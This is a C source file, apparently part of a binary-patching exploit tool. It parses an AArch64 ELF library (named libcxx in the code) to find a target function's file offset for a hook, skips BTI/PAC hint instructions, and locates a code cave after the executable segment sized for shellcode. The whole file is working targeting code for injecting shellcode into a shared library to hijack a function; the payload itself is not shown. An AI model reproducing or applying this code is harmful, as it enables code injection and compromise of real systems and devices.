#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <errno.h>
#include <unistd.h>
#include <fcntl.h>
#include <linux/elf.h>
#include <stdio.h>
#include <sys/stat.h>
#include "dw_log.h"

static int read_full(int fd, void *buf, size_t len, uint64_t off) {
    size_t done = 0;
    if (off > (uint64_t)INT64_MAX) return -1;
    while (done < len) {
        ssize_t n = pread(fd, (char *)buf + done, len - done, (off_t)(off + done));
        if (n < 0) {
            if (errno == EINTR) continue;
            return -1;
        }
        if (n == 0) return -1;
        done += (size_t)n;
    }
    return 0;
}

static int range_valid(uint64_t off, uint64_t len, uint64_t size) {
    return off <= size && len <= size - off;
}

/* NUL-terminated string inside a bounded in-memory region. */
static const char *mem_cstring(const uint8_t *buf, uint64_t region_off,
                               uint64_t region_size, uint64_t str_off) {
    if (str_off >= region_size) return NULL;
    const uint8_t *p = buf + region_off + str_off;
    if (!memchr(p, '\0', (size_t)(region_size - str_off))) return NULL;
    return (const char *)p;
}

/* Use only file-backed slack after the executable PT_LOAD's p_filesz. Arbitrary
 * zero runs inside an RX segment may be literal pools or live read-only data. */
static int find_code_cave(uint64_t file_size, uint64_t tail_off,
                          size_t shellcode_size, uint64_t *out_off) {
    long ps = sysconf(_SC_PAGESIZE);
    if (ps <= 0 || (ps & (ps - 1)) != 0) return 1;
    uint64_t page_size = (uint64_t)ps;
    if (tail_off > UINT64_MAX - 15) return 1;
    uint64_t candidate = (tail_off + 15u) & ~15u;
    uint64_t page_end = (tail_off + page_size - 1) & ~(page_size - 1);
    if (candidate < tail_off || page_end < tail_off ||
        shellcode_size > page_end - candidate ||
        !range_valid(candidate, shellcode_size, file_size)) {
        printf("no proven-safe executable tail slack (need %zu bytes)\n",
               shellcode_size);
        return 1;
    }
    *out_off = candidate;
    return 0;
}

int find_hook_target(const char *libcxx, const char *symname,
                     uint64_t *hook_target, uint64_t *payload_target,
                     uint32_t *first_instruction, size_t shellcode_size) {
    int fd = -1;
    int ret = 1;
    uint8_t *buf = NULL;
    Elf64_Ehdr hdr;
    Elf64_Shdr str_shdr;
    uint64_t executable_off = 0, executable_filesz = 0, executable_vaddr = 0;
    uint64_t tail_off = 0, dynstr = 0, dynstr_size = 0;
    uint64_t dynsym_offset = 0, dynsym_size = 0;
    struct stat st;
    *hook_target = 0;
    *payload_target = 0;
    *first_instruction = 0;

    fd = open(libcxx, O_RDONLY);
    if (fd < 0 || fstat(fd, &st) != 0) goto done;
    if (st.st_size <= 0 || (uint64_t)st.st_size > (256ULL << 20)) goto done;
    uint64_t fsize = (uint64_t)st.st_size;
    buf = malloc((size_t)fsize);
    if (!buf || read_full(fd, buf, (size_t)fsize, 0) != 0) goto done;
    if (fsize < sizeof(hdr)) goto done;
    memcpy(&hdr, buf, sizeof(hdr));
    if (memcmp(hdr.e_ident, ELFMAG, SELFMAG) != 0 ||
        hdr.e_ident[EI_CLASS] != ELFCLASS64 ||
        hdr.e_ident[EI_DATA] != ELFDATA2LSB ||
        hdr.e_machine != EM_AARCH64 ||
        (hdr.e_type != ET_DYN && hdr.e_type != ET_EXEC) ||
        hdr.e_phentsize != sizeof(Elf64_Phdr) ||
        hdr.e_shentsize != sizeof(Elf64_Shdr) ||
        hdr.e_shstrndx >= hdr.e_shnum ||
        !range_valid(hdr.e_phoff, (uint64_t)hdr.e_phnum * sizeof(Elf64_Phdr), fsize) ||
        !range_valid(hdr.e_shoff, (uint64_t)hdr.e_shnum * sizeof(Elf64_Shdr), fsize)) {
        printf("invalid or truncated AArch64 ELF: %s\n", libcxx);
        goto done;
    }

    for (uint16_t i = 0; i < hdr.e_phnum; i++) {
        Elf64_Phdr phdr;
        memcpy(&phdr, buf + hdr.e_phoff + (uint64_t)i * sizeof(phdr), sizeof(phdr));
        if (phdr.p_type == PT_LOAD && (phdr.p_flags & PF_X)) {
            if (!range_valid(phdr.p_offset, phdr.p_filesz, fsize) ||
                phdr.p_vaddr + phdr.p_filesz < phdr.p_vaddr) goto done;
            executable_off = phdr.p_offset;
            executable_filesz = phdr.p_filesz;
            executable_vaddr = phdr.p_vaddr;
            tail_off = phdr.p_offset + phdr.p_filesz;
            break;
        }
    }
    if (!executable_filesz) goto done;

    memcpy(&str_shdr, buf + hdr.e_shoff + (uint64_t)hdr.e_shstrndx * sizeof(str_shdr),
           sizeof(str_shdr));
    if (!range_valid(str_shdr.sh_offset, str_shdr.sh_size, fsize)) goto done;

    for (uint16_t i = 0; i < hdr.e_shnum; i++) {
        Elf64_Shdr shdr;
        memcpy(&shdr, buf + hdr.e_shoff + (uint64_t)i * sizeof(shdr), sizeof(shdr));
        if (shdr.sh_name >= str_shdr.sh_size) goto done;
        const char *name = mem_cstring(buf, str_shdr.sh_offset, str_shdr.sh_size,
                                       shdr.sh_name);
        if (!name) goto done;
        if (!strcmp(name, ".dynstr")) {
            dynstr = shdr.sh_offset;
            dynstr_size = shdr.sh_size;
        } else if (!strcmp(name, ".dynsym")) {
            dynsym_offset = shdr.sh_offset;
            dynsym_size = shdr.sh_size;
        }
    }
    if (!dynstr || !dynsym_offset || dynsym_size % sizeof(Elf64_Sym) != 0 ||
        !range_valid(dynstr, dynstr_size, fsize) ||
        !range_valid(dynsym_offset, dynsym_size, fsize)) goto done;

    uint64_t nsyms = dynsym_size / sizeof(Elf64_Sym);
    for (uint64_t i = 0; i < nsyms; i++) {
        Elf64_Sym sym;
        memcpy(&sym, buf + dynsym_offset + i * sizeof(sym), sizeof(sym));
        if (sym.st_name >= dynstr_size) goto done;
        const char *name = mem_cstring(buf, dynstr, dynstr_size, sym.st_name);
        if (!name) goto done;
        if (!strcmp(name, symname)) {
            if (sym.st_value < executable_vaddr ||
                sym.st_value - executable_vaddr > executable_filesz ||
                executable_filesz - (sym.st_value - executable_vaddr) < 4) goto done;
            *hook_target = executable_off + (sym.st_value - executable_vaddr);
            break;
        }
    }
    if (!*hook_target || !range_valid(*hook_target, 4, fsize)) goto done;
    memcpy(first_instruction, buf + *hook_target, 4);

    for (int adv = 0; adv < 2; adv++) {
        switch (*first_instruction) {
        case 0xd503233f: case 0xd503237f:
        case 0xd503241f: case 0xd503245f:
        case 0xd503249f: case 0xd50324df:
            *hook_target += 4;
            if (!range_valid(*hook_target, 4, fsize)) goto done;
            memcpy(first_instruction, buf + *hook_target, 4);
            continue;
        default:
            break;
        }
        break;
    }
    if (find_code_cave(fsize, tail_off, shellcode_size, payload_target) != 0) goto done;
    ret = 0;
done:
    if (fd >= 0) close(fd);
    free(buf);
    if (ret) {
        *hook_target = 0;
        *payload_target = 0;
        *first_instruction = 0;
    }
    return ret;
}
